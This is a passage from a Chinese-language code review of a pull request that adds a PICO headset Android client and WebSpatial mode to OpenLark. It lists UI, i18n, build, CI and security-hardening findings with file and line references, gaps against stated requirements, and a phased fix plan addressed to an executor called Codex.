- **S1 切换主机/账号/退出后 Agent token 不清除【已核实】：** `SecureOpenLarkStore.kt:272-274` `clearSessionSecrets()` 只 `remove(KEY_OWNER_COOKIE_ENC)`，不删 `KEY_AGENT_TOKEN_ENC`（`:283`）；`applyPairingPayload` 仅在新 token 非空时保存（`SpatialWorkspaceStore.kt:592-594`），新 payload 省略 token 时旧 token 跨服务器保留，可能把旧 Bearer 附加到新 `agentBaseUrl`。建议 origin 变更/登出/配对省略 token 时一并清除 agent token 与 agentBaseUrl。
- **S2 冷启动主线程做 Keystore GCM 解密【已核实】：** `platform/OpenLarkSpatialApplication.kt:13` 与 `platform/LaunchActivity.kt:22-24` 都调 `SpatialWorkspaceStore.shared.init`；`init` 在主线程执行 `SecureOpenLarkStore.createAndroid(...).load()`（`SpatialWorkspaceStore.kt:190-193`，Owner Cookie 与 Agent token 两次 GCM 解密，见 `SecureOpenLarkStore.kt:205-212`）。建议 IO 线程加载后再 apply 状态（内存默认值先绘首帧），并把 HoloVoice WS URL 缓存进 state，避免点击路径再 `load()`。

### `android/spacepro/.../agent/SpatialEffectsBusServer.kt`

- **S3 连接与 WS 资源无上限【已核实】：** 每连接一个协程（`:146-148`）、`wsClients` 为无界 `CopyOnWriteArrayList`（`:121`）、WS socket `soTimeout = 0` 无限阻塞（`:449`）、无服务端 ping/idle 超时；仅有单行 8 KiB（`:562`）与 body/帧 256 KiB 上限。本地调用方可开大量空闲 WS/连接耗线程内存。建议加最大 WS 客户端数、连接总数、ping/空闲超时与总请求头上限。

### `android/spacepro/.../ui/OpenLarkWebEngine.kt`

- **S4 WebView destroy 时仍挂在父容器上【已核实】：** `:255-264` `onDispose` 直接 `removeJavascriptInterface/stopLoading/destroy()`，未先 `(wv.parent as? ViewGroup)?.removeView(wv)`；主窗+分离窗两个 WebView 与反复 tear-off 周期下可能出现 Chromium "destroy while attached" 警告与 AwContents 延迟释放。
- **S5 加载指示在进度 45% 后消失、文案恒为"连接中"【已核实】：** 胶囊可见条件 `isLoading && loadProgress < 45`（`:503-507`），而 `onProgressChanged` 在 ≥85 才置 `isLoading=false`（`:344-349`）；ADB 隧道加载约 2 MB JS 时进度可能卡在 45–85 或跳过 45，期间白屏无任何指示；文案始终是 `R.string.status_connecting`（`:520` 一带），普通 reload/导航也显示"连接中"。建议改为直到 `onPageFinished` 的细进度条/常驻 spinner，并区分"加载中"与"连接中"文案。

### `android/spacepro/.../ui/OpenLarkDetachedWindow.kt`、`ui/OpenLarkMainWorkspace.kt`、`platform/LaunchActivity.kt`

- **S6 分离窗口未接系统/手柄 Back【已核实】：** `OpenLarkDetachedWindow.kt:99` 调用 `OpenLarkWebEngine(...)` 未传 `onRegisterBackNavigator`（参数默认 null，`OpenLarkWebEngine.kt:106`）；全局 `OnBackInvokedCallback` 只由主工作区注册（`OpenLarkMainWorkspace.kt:119-146` → `LaunchActivity.kt:66-79` 的静态 `activeBackHandler`）。在分离窗按 Back 会回退主 WebView 历史或 `moveTaskToBack`，分离窗自身无历史回退；分离头只有 Reload/返回主窗/Close。建议给分离窗注册窗口级 back handler（调分离引擎 `webGoBackFn`/`goBack`）或在头加 Back 按钮，并保证聚焦窗口的 handler 优先。
- **S7 麦克风权限被拒无反馈【已核实】：** `LaunchActivity.kt:59-63` 权限结果只 `pendingAudioCallback?.invoke(granted)`；`OpenLarkMainWorkspace.kt:197-207` 回调仅 `if (granted) store.toggleVoiceDictation(...)`，拒绝时按钮静默回 idle；`voice_permission_required` 文案与 capsule 的 `permissionRequired` 状态位于 `VoiceDictationController.startCapture`（`audio/VoiceDictationController.kt:223-235`），拒绝路径到不了。建议拒绝时经 store 推 banner/语音状态并引导系统设置（永久拒绝时给应用设置深链）。
- **S8 账号状态 pill 仅靠颜色且英文文案歧义【已核实】：** `OpenLarkMainWorkspace.kt:563-581` 为 9dp 状态点 + 固定"账号与连接"/"Account and connection"；状态词（已连接/连接中/请登录/未连接）只在 sheet 内；`res/values-en/strings.xml:43` `status_connected` = `"Live"`，易被理解为直播中。建议 pill 文案追加状态词或至少补 `semantics`/contentDescription，英文改 `Connected`。

### `android/spacepro/.../ui/OpenLarkAuthSheet.kt` 与 web 登录 `src/client/features/auth/`、`src/client/i18n/resources.ts`

- **S9 认证 sheet 无 scrim，点空白即关闭并丢失输入草稿【已核实】：** `OpenLarkAuthSheet.kt:115-116` 根 `Box` 用 `GlassSurface` 背景 + `pointerInput { detectTapGestures(onTap = { onDismiss() }) }`；卡片 `:122-125` 有自己的 `detectTapGestures(onTap = {})` 吞点击；`passwordDraft`/`totpDraft`/`hostDraft` 是 sheet 内 `remember`（如 `:99`），而 sheet 由 `OpenLarkMainWorkspace.kt:306-337` 的 `AnimatedVisibility` 承载，关闭即 dispose。误触大边距会丢掉已输密码/TOTP。建议改用与命令面板/审批门一致的 scrim+居中卡片；表单脏或 QR 进行中禁用点外关闭（保留 X 与 B-Y 返回），草稿可上提 store。
- **S10 五个账号槽一行过窄【已核实（布局代码）；实际省略待真机】：** `OpenLarkAuthSheet.kt:494-535` 五个 `Button(Modifier.weight(1f).height(60.dp))` + 16dp 间距，sheet `widthIn(min=540.dp, max=680.dp)`（`:122`）；540dp 卡宽下每槽约 85dp，扣除按钮内边距/状态点/间距后标签空间约 48dp，"账号 N"与短账号名会省略。建议改 `FlowRow`（每行 2–3 个）或横向滚动 60dp 芯片，给最小宽度并允许换行。
- **S11 服务器地址编辑按钮离地址文本过远【已核实（布局代码）；距离为截图采样】：** `OpenLarkAuthSheet.kt:393-425` 文本 `Column(Modifier.weight(1f))` 含标签+URL，60dp 编辑 `IconButton` 是 Row 最后一个子；连接截图中地址在左侧、铅笔圆钮在面板最右，眼动目标跨度大。建议编辑钮紧跟地址或整行成为 60dp+ 点击进入编辑。
- **S12 图标语义错配【已核实】：** 飞书登录 tab 用 `R.drawable.ic_action_qr`（`OpenLarkAuthSheet.kt:205`，QR 只是次级按钮）；"账号与连接" header 用桌面显示器图标 `ic_action_monitor`（`:143`）。建议分别换飞书/链接图标与账号/盾牌图标。
- **S13 同一任务三种蓝、两套 CTA 语义【代码 token 不一致已核实；截图取色本次未重采样 → 待核实】：** 空间 token `src/client/styles/spatial-mode.css:25` `--ol-sp-link: #245bb4`（与 `ui/SpatialPalette.kt:43` `LarkBlue = 0xFF245BB4` 一致），但 `res/values/colors.xml:3` 另有 `lark_primary #3370FF`；登录截图中"忘记密码？"是 UD 链接蓝约 `#1456F0`（`src/client/features/auth/owner-password-help.tsx` 用 `Button variant="link"`，未被空间 token 覆盖）；CTA 颜色在 web owner 主按钮墨黑 `#202329`、Compose Owner 密码按钮 LarkBlue（`OpenLarkAuthSheet.kt:379-382`）、HostConfig 主按钮墨黑（`:454-457`）、OfficialLogin 主按钮 LarkBlue（`:310-313`）之间切换。建议在 shell/spatial CSS 覆盖 UD link/primary token，统一 CTA 语义（建议：Owner/连接验证用墨黑，飞书/agent 动作用 `#245BB4`），Compose 与 web 对齐，删除或对齐未用的 `#3370FF`。
- **S14 "忘记密码？"在头显内是 CLI 死路【已核实】：** `src/client/features/auth/owner-password-help.tsx:27` 展开为 `npm run owner:reset-password`、停止主机 OpenLark 服务等终端步骤，头显无法执行，也未指向 Mac 侧 provision/文档。建议 shell/spatial 模式替换为"请在运行 OpenLark 的电脑按 `docs/pico-space-pro.md` 重新配置会话或执行密码重置"，桌面标准布局保留完整 CLI 帮助。
- **S15 登录文案与品牌名不一致【字符串已核实；下划线样式为截图观察】：** web owner 表单字段仅"密码"（`src/client/i18n/resources.ts:23635` 一带），`ownerSubtitle`="先验证 Open Lark 账号，再继续 Lark 登录"（`:23640`）、`ownerTitle`="验证 Open Lark"（`:23648`），英文回退 `ownerTitle: "Unlock Open Lark"`（`:1944`）与三份 manifest 的 `Open Lark Spatial`/`Open Lark XR` 都用两词 "Open Lark"；原生 `app_name` 与全部文档/PR 文案用 "OpenLark"。次要浏览器链接默认下划线且"不必登录飞书"措辞预设用户理解 Owner/飞书区别。建议统一品牌为 OpenLark；字段改"OpenLark 管理员密码"；浏览器链接改"用飞书登录（内置浏览器）"并配说明；链接去下划线改玻璃列表行样式（保留 60dp 目标）。
- **S16 语言选择器不显示当前语言名、下拉行低于 60dp【机制已核实；渲染待截图】：** `src/client/features/auth/login-tools.tsx:47-55` 用 `isUiLanguage(i18n.resolvedLanguage)` 判定，而 `src/shared/ui-languages.ts:15-31` 的 key 是 `zh-CN`，i18n resolved 可能为 `zh`，导致 `current=undefined`、触发器只剩地球+箭头；空间 CSS 的 60dp 规则只覆盖 `.login-page button`，未覆盖 Radix 门户里的 `[role="option"]`（约 36–40dp 行高）。建议先归一 locale 到 UI_LANGUAGE key 再查标签；给 listbox option 加 min-height 60px/字号 ≥16px 并让门户继承浅色 token；触发器显示"简体中文/English"。

### `android/spacepro/.../ui/SpatialEffectsOverlay.kt`

- **S17 审批确认按钮固定 60dp 高，长 actionLabel 有裁剪风险【已核实】：** `:757-780` 确认按钮 `Modifier.height(SpatialPalette.ActionButtonHeight).widthIn(max = 320.dp)`，文本 `16.sp`、`maxLines = 2` + Ellipsis；agent 可传任意长度 `actionLabel`（`SpatialEffectsParser.kt:175` 默认英文 `Confirm & Execute` 仅特判本地化为"捏合确认"，`SpatialEffectsOverlay.kt:630-637`），长中文标签两行+按钮内边距可能超过固定高度。建议改 `heightIn(min = 60.dp)` 允许增高，或单行省略并在卡片正文展示完整标签。
- **S18 简报队列计数硬编码且未本地化【已核实】：** `:451-453` 简报队列 `if (queueCount > 1) Text("1 / $queueCount")`，无字符串资源（`res/values/strings.xml` 无 briefing queue 键）。注意审批 modal 的计数已用 `R.string.approval_count`（`values/strings.xml:42`"待处理 %1$d 项"、`values-en:42`"%1$d pending"、`values-zh-rCN:41` 同中文），无需改。建议新增 `briefing_queue_position`（"第 %1$d / %2$d 条"）并传活动索引。
- **S19 Spotlight 左上 pill 可能与左侧跟随 TabBar 碰撞【待核实（真机几何）】：** `:284-341` pill 为 `Alignment.TopStart`、`padding(start=24, top=18)`，内含眉题+`widthIn(max=320)` 标题+聚焦按钮+60dp 关闭，整体可宽约 500dp；原生 `TabBar(followViewpoints=setOf(Front, Left/Right))` 是左缘轨道（`OpenLarkMainWorkspace.kt:89-91,341-407`）。建议为 TabBar 预留 gutter（LTR start ≈ 96–110dp，RTL 镜像）或把 spotlight 锚到 TopCenter/TopEnd，并按真机 TabBar 度量验收。

### `android/spacepro/.../ui/SpatialCommandPaletteSheet.kt`

- **S20 命令面板密集、无搜索与分组【已核实】：** `:158-207` 四个 OLK 快捷 tile，`:237-295` "全部功能模块" 16 个 wrap 文本 chip + rail 开关；全文件无 TextField/过滤逻辑（grep 仅见模块过滤渲染）。原生 TabBar 已覆盖 5 个主模块、底部 Toolbar 有 4 个动作，面板内 21+ 目标且混入 agent -centric 命令（上下文采集、收件箱摘要）。建议分"常用操作/全部模块"组并加文本过滤；agent 命令仅在 olk/effects 上下文活跃时显示；chip 保持 60dp 高。
- **S21 自定义 QuickCommandTile 的眼动反馈可能与 PICO 输入管线不兼容【待核实（真机眼动）】：** `:301-368` 用自定义 `Row.clickable` + `MutableInteractionSource` + `collectIsHoveredAsState/collectIsFocusedAsState` 手画 2dp LarkBlue 边框；App 其余部分用 PICO 设计库 `Button/IconButton`（自带空间 gaze/press 状态）。Compose hover/focus 由指针/键盘事件驱动，PICO 眼动是否把 gaze-hover 喂给裸 `clickable` Row 未验证（PR 自己把眼交互列为待佩戴验证）。建议改用 PICO `Button`/`Surface` 可点击组件或接入空间 gaze focus API，并在真机逐 tile/账号槽验 hover/focus/press。

### `src/client/features/spatial/`、`src/client/styles/spatial-mode.css`、`src/client/index.html`

- **S22 纯 WebSpatial 模式下双导航并存【已核实】：** 隐藏 web `.global-nav` 的规则要求 `html[data-spacepro-shell="1"]`（`src/client/styles/spatial-mode.css:203-210`），零 APK 路径无该标记，于是 web 自有产品 rail（重样式后）与底部 HUD 的同目的地按钮同时出现，再加 Detach/Demo/2D 共 8+ 按钮。建议纯 spatial 模式用 `html[data-spatial-mode="1"]` 隐藏 `.global-nav` 或让 HUD 成为唯一 rail；去除重复目的地；2D Mode 收进溢出菜单。
- **S23 `index.html` 注入合成路由 shim【存在性已核实；运行时惰性待验】：** `src/client/index.html:248-260` 在 `!window.route` 时注入合成 `window.route`/`window.routes`（含 `/spatial-demo` 与 `/`，路由条目见 `:253-255`）。建议确认真实路由器启动后 shim 不干扰引导，Demo 删除时一并清理该条目。

### `public/app.webmanifest`、`src/client/public/app.webmanifest`、`plugins/open-lark/server/app.webmanifest`

- **S24 三份 manifest 重复且无同步机制，配色与浅色产品设计冲突【重复/深色值已核实】：** 三份均为 103 行新文件且内容一致（含 B4 的 Demo shortcut）；PR 内未发现生成/拷贝脚本或 drift 检查；`public/app.webmanifest:11-12` `background_color:#0b111b`、`theme_color:#101926` 为深色海军色，与白色玻璃设计及浅色启动体验不一致。建议单一源 manifest，经插件构建拷贝到其余位置并加 drift 检查（可挂 `npm run check:plugin`/`check:docs`）；配色改 `#f7f8fa`/`#ffffff`；Demo shortcut 随 B4 删除；名称本地化见 M2。

### `plugins/open-lark/src/`

- **S25 审批门 MCP 工具误标 `idempotentHint: true`【已核实】：** 五个 spatial 工具共用 `SPATIAL_EFFECT_ANNOTATIONS`（`plugins/open-lark/src/main.ts:2370-2376`，使用点 `:2408,:2444,:2470,:2501,:2531`，`spatial_approval_gate` 注册于 `:2483`、注解于 `:2501`）。发起审批会创建在途记录与长轮询等待者并有物理 UI 副作用，重复 id 覆盖在途记录（M3），不满足幂等语义。建议审批工具改 `idempotentHint: false`（status/clear 类只读可保留 true），或文档明确 id 去重语义。
- **S26 调用方 Abort 被改写为总线超时【已核实】：** `plugins/open-lark/src/spatial-effects.ts:313-320` 的 catch 对任何 `error.name === "AbortError"` 都抛 `Space Pro Effects Bus timed out at ...`，外部 `AbortSignal` 取消（MCP/CLI 取消）与内部超时无法区分；提交的 bundle `plugins/open-lark/server/olk.mjs` 同样含此逻辑。建议先判断 `externalSignal?.aborted` 并 rethrow 原 AbortError（或专用 AbortError），再做超时映射；改后重新构建提交 bundle。

### Android 配置、构建、脚本与 CI

- **S27 明文回环策略与解析器/脚本不一致，LAN 明文输入得到通用错误【已核实】：** `android/spacepro/app/src/main/res/xml/network_security_config.xml:9-12` 明文域仅 `127.0.0.1`、`localhost`（无 `::1`）；而 `ConnectionConfigParser.isLoopbackOrigin`（`ConnectionConfigParser.kt:62-66`）与 `scripts/spacepro-provision-local.sh` 的 host 正则接受 `[::1]`，配置可通过校验却被平台明文策略拦截。另一方面认证 sheet 接受任意 `http://` 主机，用户按自然习惯填 LAN 地址（示例 `<private-ip>:3333`，无 adb reverse）会触发 `ERR_CLEARTEXT_NOT_PERMITTED` 并映射为通用离线/兜底页（`OpenLarkWebEngine.kt:666-676` 一带，映射细节沿用评审）。建议 NSC 补 `::1` 或从接受集移除；UI 对明文失败给"仅允许回环/adb reverse 或 HTTPS"的针对性说明，或提供显式 LAN 明文域开关。
- **S28 Release 未开混淆、无签名配置、版本号不一致【已核实】：** `android/spacepro/app/build.gradle.kts:34-37` release `isMinifyEnabled = false`（虽有 `proguard-rules.pro`）；全文件无 `signingConfig`（grep 为空），当前只有 debug 签名 APK 与未签名 release；`versionName = "0.1.0"`（`:20`）而 `android/spacepro/vibelab.yaml:30-31` 为 `version.name: V0.2.0`、`OpenLarkApiClient.kt:601` `SPACEPRO_VERSION = "0.2.0"`（并进入 PKCE User-Agent，`:116`）。PICO Store 发布前需开 R8 并核对 keep 规则、经 CI/keystore 属性配置 release 签名（`.gitignore` 已排除 `*.jks`/`*.keystore`/`local.properties`）、对齐版本号。
- **S29 provision 脚本把"序列号不可读"误报为"多设备"【已核实】：** `scripts/spacepro-provision-local.sh:196-200` 在 `ro.serialno` 为空/`unknown` 或多个设备硬件 serial 不一致时都打印 `ERROR: Multiple devices are online. Select the intended headset with --serial.`；前者是 ADB 授权/设备属性问题，引导用户加 `--serial` 无效。建议区分两类错误文案与处置。
- **S30 Android 模块没有 GitHub CI 门【已核实】：** `.github/workflows/ci.yml` 只有 `style-guards` 与 Node/web/desktop 的 `quality-gates`（`:46`、`:70`），全文件 grep 无 `android`/`gradlew`/`spacepro`；Android 编译、44 测试、lint、APK 签名/对齐只在作者机与评审隔离副本验证。建议新增 `android-spacepro.yml`（JDK 21、Android SDK、Gradle 8.13）跑 `testDebugUnitTest`、`lintDebug`（error 即失败）、`assembleDebug`、`apksigner verify`、`zipalign -c -P 16`，上传 APK/lint 报告；这与本仓 `MASTER_BACKLOG.md` T08 已规划的硬化切片一致。

### 工程组织与资源

- **S31 巨型 PR 混合多个独立交付物，含一处无关文档空白改动【已核实】：** 150 文件把 Android 客户端、Web 空间模式+Demo、插件/CLI/MCP/Bus、provision 脚本+技能捆在一个 PR；`docs/stand-in-mode.md` 的唯一改动是 `concurrency` 表格行的列填充空格对齐（`git diff` 确认 1 行增删、无内容变化）。建议 B4 删除 Demo 后，把 stand-in 文档改动移出本 PR（独立小 PR）；后续 Android 安全硬化、Android CI、Web i18n、UI 修复按主题拆成可独立评审/回滚的提交或 PR。
- **S32 两个 3D 图标层文件字节相同【事实已核实；管线预期待确认】：** `android/spacepro/app/src/main/res/drawable/icon_3d_layer_0.png` 与 `icon_3d_sdf_0.png` 的 SHA-256 均为 `2bf78185e4a1975aca2b77e2ff831cbd3d2b0f7b28931fe020730e50bc96b748`。可能是有意让 SDF 组复用基础层；需对照 PICO `icon.3d.list`/`icon.sdf.list` 管线文档确认是否要求不同输入。另：评审已哈希验证 512px Dock 图标与本机已安装 Open Lark 的 `icon.icns` 中 `ic09`/`ic14` 条目逐字节一致（`openlark_dock_icon.png` SHA-256 `a2c61c39…2313a`），该图标复用声明可信。
- **S33 截图/视频证据停留在旧提交【与 G2 同源，此处记代码侧影响】：** 见第四节 G2；最后两个 head 提交晚于唯一真机面板截图，所有 M6/S19/S21 等空间布局与眼动条目都需要在修复后 head 重新取证。

---

## 四、与用户要求的差距

| 编号 | 用户/项目既定要求（来源） | PR 实际交付 | 差距与处置 |
|---|---|---|---|
| G1 | **生产级、真实数据，不要 demo/mock/假数据**（四份评审中 intent 评审明确作为所有者验收要求；本仓 `MASTER_BACKLOG.md` T06 要求真实 Owner 会话 E2E） | 生产包内置完整假数据 Demo 路由、HUD 入口、三份 manifest 快捷方式，且绕过登录（B4） | 阻断：合并前删除或构建隔离；删除后补一条"生产产物不含 /spatial-demo"的构建检查 |
| G2 | **当前 head 的真机截图/视频证据**（PR 自身验证门槛；T06/T10 要求真实鉴权链路与脱敏录屏） | 仅一张旧提交（`2bcb8bb3f`）的账号面板真机截图与一张浏览器组件预览图；无视频；head 两个最新提交（图标/分享/搜索修复）无设备证据；`vibelab.yaml` `videos: []` | 合并前或紧随的强制验收门：在修复后 head 出 launcher/Dock 3D 图标、主工作区 TabBar/Toolbar、账号面板、系统分享→选择器、附件多选/视频确认、审批门截图 + 至少一段交互视频；用 provision 脚本注入真实会话跑消息/搜索/文档/日历/审批只读链路并脱敏录屏（对应 T06，需用户在场授权与排窗） |
| G3 | **头显自动发现 Mac/agent、免手动配对**（用户 2026-12-03 18:38 最尖锐要求；`MASTER_BACKLOG.md` T09/T13：NSD+扫码+持久信任+Mac 入口） | 只有 ADB 脚本化凭据交接（实现质量高、测试全）与一个无生产者的 `openlark://pair` 深链；Android 无 NSD/mDNS/Bonjour 代码、无 CAMERA/扫码；首跑引导断裂（M8） | 本 PR 范围需明确：要么补 mDNS 广播/发现 + Mac 端配对 QR（App 加 CAMERA+扫码）+ 持久信任，要么在 PR 描述/文档如实把本版定位为"ADB provision 开发路径"，免配对作为紧随的独立 PR（T13 原型已在 backlog）；不能把脚本流程表述为自动发现 |
| G4 | **简体中文为默认语言**（项目一贯要求；原生 APK 已满足） | APK 内中文完整；零 APK WebSpatial 路径 HUD/语音/echo/manifest 全英文（M2）；语言选择器当前语言标签失效（S16）；品牌名 Open Lark/OpenLark 混用（S15） | 主要问题 M2 + S15/S16：spatial 字符串全量入 i18n、zh-CN 默认、manifest 本地化、品牌统一；补 i18n 键完整性测试覆盖 spatial 命名空间 |
| G5 | **合并候选 CI 绿、验证叙述与 head 一致**（门禁与可审计性；T07 主线红修复） | head Linux 质量门红（20+2 失败，多为主线基线漂移）；PR 描述引用旧 run；Android 无 CI（S30） | M1 + S30：先修/独立修主线基线或 rebase 取绿；PR 验证章节更新到 `483a1ea`；新增 Android CI；红门不得在无跟踪/waiver 下合并 |

安全模型层面的额外差距：PR 文档/技能把物理审批门描述为发送前强制确认，但代码中门是可选原语（M7）；总线"严格回环隔离"被当作唯一安全边界，缺少调用方认证（B2）。这两项需在代码或文档中对齐承诺与实现。

---

## 五、已复核可靠、修复时不要破坏的部分

四份评审交叉确认、本次抽查未发现问题的区域，Codex 修改时应保持并补测试锁定：

- **凭据静态保护：** Owner Cookie 与 Agent token 用 AndroidKeyStore AES-256-GCM（随机 IV、GCM tag）存 MODE_PRIVATE；`allowBackup="false"` 且 backup/data-extraction 规则排除 sharedpref；`.gitignore` 排除 keystore/local.properties；Android 主源码无 `android.util.Log`，diff/截图无密钥、真实 IP、序列号或个人数据。
- **Provision 脚本：** Cookie 不经 argv/`ps`/日志（stdin/fd/env/token 文件）；loopback-only 主机校验、禁重定向、绕过代理；先调 `/api/owner-auth/status` 验证 `authenticated:true, enabled:true` 再 staging；staged 文件 `umask 077`、消费后零填充删除、EXIT trap 清锁；多设备 serial 歧义拒绝而非猜测；8 个脚本测试在 CI 通过。
- **认证流程：** PKCE 用 32 字节 SecureRandom state/verifier、常量时间比较、10 分钟 TTL 与 origin 绑定（`network/PkceBrowserLoginManager.kt`）；密码框 `PasswordVisualTransformation` 并清草稿；Cookie bridge 严格按源作用域，Owner `/api` 请求不附 Bearer；会话刷新有 revision 守卫防止旧账号/旧主机响应覆盖新状态（`SpatialWorkspaceStore.kt:144,340-364,607-714,850-870`）。
- **隐私与音频：** RECORD_AUDIO 运行时按需申请；16 kHz PCM 限定 30 s 且 `onPcmCaptured` 未接入外发 sink（音频留设备端，字幕走只收 HoloVoice WS）；文本分享有长度/清洗/源匹配并经用户选收件人发送；文件选择器拒绝同 UID provider 并在异步步骤重验信任。
- **依赖与构建：** 新 npm 依赖 `@webspatial/core-sdk`/`react-sdk@2.0.0` 来自官方 registry 且 lock 有 integrity；Gradle wrapper 用官方 distribution 且 `validateDistributionUrl=true`；PICO SDK 走配置的 HTTPS 镜像；Android 44 测试/lint/APK 对齐由评审在隔离环境复现通过；PR 新增 web/plugin/script 测试在 head CI 全绿。

---

## 六、建议的修复顺序（给执行者 Codex）

> 工作树：在 open-lark 仓库基于 `483a1ea5a73257102145d3a06dbc7e6183f85bb8` 建修复分支或独立 worktree；按编排约定，#4304 PR 分支的写入/推送先确认所有权，不 force-push。每一步都带测试，最后统一跑门禁。

**阶段 0｜基线与分支（0.5 天）**

1. 建分支；本地跑 `cd android/spacepro && ./gradlew :app:testDebugUnitTest :app:lintDebug`（JDK 21 + Android SDK 37）确认 44 测试/0 error 基线；web 侧跑 spatial 相关测试与 `npm run check`（i18n、style）。
2. 对照 M1 拉取 run `47179835531` 日志，确认 20+2 失败均为基线漂移；按 T07 在 main 独立修 i18n 键/HK 预算/docx 浏览器用例（或确认 main 自身 CI 状态），本分支 rebase 最新 main。

**阶段 1｜安全阻断闭环（B1 + B2 + B3 + M4，同一信任边界，一起改，2–3 天）**

3. 新增集中可信 URL 解析（建议 `network/TrustedNavigation.kt` 或在 `ConnectionConfigParser` 加 `resolveTrustedTarget(baseHost, raw): Result<String>`），规则与 `handleOpenDeepLink:293-302` 完全一致；在 `navigateWebPath`/`tearOffCurrentWindow` 入口统一调用，覆盖 bus、overlay、spotlight、toast、briefing、快捷命令；拒绝路径要有用户可见反馈与 bus 错误响应。先写失败测试（外域 https、lookalike 域、协议相对、相对路径、带 query）。
4. Bus token：`SecureOpenLarkStore` 增加每安装随机 token（Keystore 加密存储）；`SpatialEffectsBusServer` 增加 token 校验（HTTP Bearer/头、WS `?token=` 或子协议）、精确 Origin 白名单（URI 解析 host 集合 `127.0.0.1/localhost/::1`）、WS 握手 Origin 校验、`/command` Content-Type 校验、快照鉴权裁剪；未授权返回 401/403。
5. 打通 token 交接：`scripts/spacepro-provision-local.sh` 经 `run-as` 私有文件读/写 token（复用 staged 模式与 trap），导出环境变量；`plugins/open-lark/src/spatial-effects.ts` 的 `SpatialEffectsClient` 带 token；`olk spatial` 命令与 MCP `spatial_*` 的 `busUrl` schema/配置透传；更新 `skills/openlark-spacepro/SKILL.md` 与 `docs/pico-space-pro.md` 安全章节。同步重建 `plugins/open-lark/server/olk.mjs` bundle 并修 S26 的 abort 映射。
6. Intent 收口（B3）：新增主机变更确认 sheet（展示完整新 origin 与配置项），`applyPairingPayload`/`handleLocalProvisioningIntent` 改为"解析→待确认→提交"两阶段；WebView `shouldOverrideUrlLoading` 来的 pair 不自动应用；Manifest 删 catch-all、pair 精确 host；provision 改一次性 nonce（staged 文件 + extra 比对）；删除 `EXTRA_OWNER_COOKIE`/`EXTRA_DEBUG_TOKEN` 直传 extra。
7. WebView 加固（M4）：`allowFileAccess=false`、第三方 Cookie false、`MIXED_CONTENT_NEVER_ALLOW`、`onCreateWindow` 跨源交系统浏览器；回归文件选择。
8. 测试：Bus 401/403、lookalike Origin、text/plain CSRF 不执行、WS 无 Origin 拒绝、导航外域拒绝、Intent 未确认不变更、nonce 不匹配拒绝；Kotlin 与 TS 两侧都要有。

**阶段 2｜稳定性与同意原语（B5 + M3 + M7，1 天）**

9. Bus 连接隔离：每连接 `runCatching { Throwable }` + 独立 supervisor；Store scope 加 `CoroutineExceptionHandler`；补畸形/超大/分发抛异常测试，断言 accept 不中断（B5）。
10. 审批门语义：服务端生成 gate id、重复 pending 拒绝；队列上限与驱逐 dismiss；records TTL/容量淘汰；modal 过期定时器 + Expired resolve；`stop()` 按 gateId 完成；审批 MCP 工具改 `idempotentHint:false`（S25）；简报计数本地化（S18）、按钮 `heightIn(min=60dp)`（S17）。
11. 决策 M7：优先把 approval gate 接入 MCP write/reply 与 `olk` 发送路径（bus 可达时默认等待批准、可配置 opt-out）；若本 PR 不做强制，至少改写文档/技能/PR 描述明确其原语定位。

**阶段 3｜移除 Demo 与 Web 空间产品化（B4 + M2 + S22/S24，1–2 天）**

12. 删除 Demo 全套（页面/数据/路由/HUD 按钮/三份 manifest shortcut/死测试/index.html 条目）；加生产构建不含 `/spatial-demo` 的断言；三份 manifest 改单一源 + 生成/ drift 检查 + 浅色配色。
13. spatial 全部字符串入 i18n（zh-CN 默认 + en），含 HUD/voice/echo/manifest；修语言选择器 locale key 归一与 option 60dp（S16）；统一品牌 OpenLark 与 auth 文案（S15/S14）；统一色彩/CTA token（S13）；Echo-Guard 接真实音频状态或降级静态（M5）。
14. 纯 spatial 模式隐藏重复 `.global-nav`、HUD 去重目的地、2D/Demo 类入口收溢出菜单（S22）。

**阶段 4｜原生 UI 细节与布局（M6 + S6–S12、S19–S21，1–2 天，部分依赖真机）**

15. 底部 inset token 与 Ribbon/CSS 避让（M6）；分离窗 Back 注册（S6）；麦克风拒绝反馈（S7）；pill 状态词/`Live`→`Connected`（S8）；AuthSheet scrim 与草稿保护（S9）、账号槽 FlowRow（S10）、地址编辑就近（S11）、图标语义（S12）；spotlight 避让 TabBar（S19）；命令面板搜索分组（S20）；QuickCommandTile 改用 PICO 按钮组件（S21）；WebView destroy 摘父（S4）、加载指示（S5）；agent token 清理（S1）、Keystore 异步加载（S2）；Bus 连接上限（S3）；NSC `::1` 与明文错误文案（S27）；release R8/签名/版本对齐（S28）；脚本 serial 文案（S29）。

**阶段 5｜门禁与证据（与阶段 1–4 并行准备）**

16. 新增 `.github/workflows/android-spacepro.yml`（S30）：JDK 21 + Android SDK + Gradle 8.13，`testDebugUnitTest`、`lintDebug`（0 error）、`assembleDebug`、`apksigner verify`、`zipalign -c -P 16`，产物上传。
17. CI 转绿：rebase 含 T07 基线修复的 main 后重跑 `gh pr checks 4304`（或修复分支 PR），更新 PR 描述验证章节到新 head 的 run 与准确计数；CSS 预算收紧或说明。
18. 真机验收（需用户在场授权与设备排窗，对应 G2/T06）：在最终 head 装 debug 包，用 `spacepro-provision-local.sh --cookie-stdin` 注入真实 Owner 会话；跑消息/群聊/搜索/文档/日历/审批 5 条只读链路；逐项验 M6/S19/S21 的眼动+捏合、冷启动、tear-off Back、系统分享、附件多选/视频确认、审批过期；产出当前 head 截图与脱敏录屏到 `docs/device-evidence/openlark-real-auth/`。
19. 文档收尾：`docs/pico-space-pro.md` 更新 token 模型与威胁模型、首跑指南（M8）、明确本版配对边界（G3）；决定免配对（mDNS+QR，T13）是本 PR 扩展还是紧随独立 PR，并在 PR 描述如实声明。

**合并前检查清单：** `gh pr checks` 全绿（或红项有 main 修复 PR + 书面 waiver）；B1–B5 全部有代码与测试证据；`/spatial-demo` 不出现在生产产物与 manifest；Android CI 绿；新增安全测试通过；真机证据按 G2 归档或明确为合并后首个门禁任务；PR 描述的 head SHA、测试计数、设备证据与最终提交一致。

---

*本文件由四份独立评审（correctness / uiux / security / intent）合并整理，所有阻断与主要条目均经 head `483a1ea5a73257102145d3a06dbc7e6183f85bb8` 源码或 CI 日志抽查；标注【待核实】的条目需真机/渲染/动态验证后再闭环。*
